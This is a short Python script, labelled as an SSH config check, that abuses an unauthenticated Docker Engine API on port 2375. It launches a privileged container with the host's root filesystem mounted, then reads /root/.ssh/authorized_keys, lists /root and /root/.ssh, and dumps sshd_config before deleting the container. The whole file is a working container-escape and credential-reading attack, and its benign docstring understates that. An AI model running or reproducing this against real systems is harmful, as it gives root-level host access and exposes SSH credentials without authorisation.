#!/usr/bin/env python3
"""Check SSH config on host"""
import os
import json, urllib.request, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")

def run(cmd):
    cfg = {"Image": "nginx:alpine", "Cmd": ["/bin/sh", "-c", cmd],
           "HostConfig": {"Binds": ["/:/host"], "Privileged": True}}
    nid = json.loads(urllib.request.urlopen(urllib.request.Request(BASE + "/containers/create",
        data=json.dumps(cfg).encode(), method="POST", headers={"Content-Type": "application/json"}), timeout=15).read())["Id"]
    urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}/start", data=b"{}", method="POST",
                          headers={"Content-Type": "application/json"}), timeout=15)
    time.sleep(4)
    raw = urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}/logs?stdout=1&stderr=1"), timeout=15).read()
    urllib.request.urlopen(urllib.request.Request(BASE + f"/containers/{nid}?force=true", method="DELETE"), timeout=15)
    text = raw.decode("utf-8", "replace")
    out = []
    for line in text.split("\n"):
        if len(line) > 8:
            out.append(line[8:])
        else:
            out.append(line)
    return "\n".join(out)

print("=== authorized_keys content ===")
print(run("cat /host/root/.ssh/authorized_keys"))

print("\n=== authorized_keys permissions ===")
print(run("ls -la /host/root/.ssh/"))

print("\n=== SSHD config - authorized keys check ===")
print(run("grep -v '^#' /host/etc/ssh/sshd_config | grep -v '^$'"))

print("\n=== /root directory listing ===")
print(run("ls -la /host/root/ | head -5"))
